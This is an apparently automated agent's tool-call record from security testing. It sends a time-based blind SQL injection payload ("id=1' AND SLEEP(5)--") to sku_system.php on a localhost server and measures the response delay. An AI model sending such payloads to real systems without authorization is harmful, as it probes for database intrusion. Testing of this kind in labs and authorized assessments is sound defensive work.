# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对sku_system.php发送时间盲注Payload，检查响应延迟

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, success when HTTP 200 returned; watch for response delay \u003e5s indicating time-based SQLi. If delay \u003c5s, time-based SQLi likely not present.","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"id=1' AND SLEEP(5)--","content-type":"application/x-www-form-urlencoded","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_system.php"},"human_readable_thought":"对sku_system.php发送时间盲注Payload，检查响应延迟","identifier":"test_sku_system_sqli_time_blind"}
```

